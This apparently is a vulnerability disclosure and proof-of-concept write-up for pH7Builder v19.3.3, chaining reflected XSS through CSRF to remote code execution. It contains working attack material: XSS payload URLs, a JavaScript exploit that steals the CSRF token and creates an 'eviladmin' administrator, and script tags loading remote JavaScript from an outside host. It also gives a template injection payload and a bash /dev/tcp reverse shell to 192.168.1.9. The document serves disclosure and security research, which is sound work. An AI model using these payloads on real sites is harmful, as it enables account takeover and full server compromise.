# pH7Builder-ReflectedXSS-to-RCE

## Summary


Affected version: pH7Builder v19.3.3

## Disclosure & Acknowledgment

An email reporting this vulnerability was sent to the ph7Builder developers on November 10, 2026, following the project's [Security Policy](https://github.com/pH7Software/pH7-Social-Dating-CMS/security).

However, I have not received any response or acknowledgment of my vulnerability report.

Proof:

![Evidence](evidence/image20.png)


## Walkthrough

### Reflected XSS

```
http://localhost/ph7/login?x=%22%3E%3Cimg%20src=x%20onerror=alert(1);%3E
```

![Image 1](evidence/image1.png)

Searching for '<link rel="canonical" href' in the page source:
```
http://localhost/ph7/login?x=">XSS%20Payload
```

![Image 2](evidence/image2.png)

Chain XSS to do CSRF attack and create a new admin:

```
http://localhost/ph7/admin123/admin/add
```

![Image 3](evidence/image3.png)


```
const target = "http://localhost/ph7/admin123/admin/add";

async function exploit() {
    try {
        const response = await fetch(target, {
            credentials: "include"
        });

        const html = await response.text();
        const doc = new DOMParser().parseFromString(html, "text/html");

        const token = doc.querySelector('input[name="security_token"]')?.value;

        if (!token) {
            console.error("No security_token field found");
            return;
        }

        const form = document.createElement("form");
        form.action = target;
        form.method = "POST";

        const fields = {
            submit_add_admin: "form_add_admin",
            security_token: token,
            username: "eviladmin",
            mail: "eviladmin@ph7.local",
            password: "Passw0rd!123",
            first_name: "john",
            last_name: "whatever",
            sex: "male",
            time_zone: "-6"
        };

        for (const [name, value] of Object.entries(fields)) {
            const input = document.createElement("input");
            input.type = "hidden";
            input.name = name;
            input.value = value;
            form.appendChild(input);
        }

        document.body.appendChild(form);
        form.submit();

    } catch (e) {
        console.error("Blocked:", e);
    }
}

exploit();
```


```
http://localhost/ph7/admin123/admin/browse?x="><script src="http://192.168.1.9:9001/csrf.js">
```

![Image 4](evidence/image4.png)

Proof that eviladmin was created:

![Image 5](evidence/image5.png)

Then we can login as eviladmin:

![Image 6](evidence/image6.png)

![Image 7](evidence/image7.png)

![Image 8](evidence/image8.png)

### Reflected XSS to Authenticated/privileged arbitrary file-write to a code execution

```
http://localhost/ph7/admin123/file/publicEdit?file=templates/themes/base/tpl/layout.tpl
```

Load …/file/publicEdit?file=templates/themes/base/tpl/layout.tpl, drop the payload in the beginning and save:
```
{{ echo 'RCE-PROOF-' . (7*7) }}
```

![Image 9](evidence/image9.png)

![Image 10](evidence/image10.png)


To see the output: layout.tpl is the global wrapper, so load any front-end page, the homepage http://localhost/ph7/ or http://localhost/ph7/login, then View Source (Ctrl+U) and search for A7-4-RCE-PROOF-49. If it’s there, PHP executed = RCE confirmed.

![Image 11](evidence/image11.png)

Rev shell payload:

```
{{ system('bash -c "bash -i >& /dev/tcp/192.168.1.9/4444 0>&1"') }}
```

![Image 12](evidence/image12.png)

To trigger the shell, visit:
```
http://localhost/ph7/
```

![Image 13](evidence/image13.png)



### Automation:

Run the script:

```
http://localhost/ph7/admin123/user/browse?x=%22%3E%3Cscript%20src=%22http://192.168.1.9:9001/rce.js%22%3E
```

![Image 12](evidence/image14.png)

Trigger the revshell: 

```
http://localhost/ph7/
```

![Image 13](evidence/image15.png)
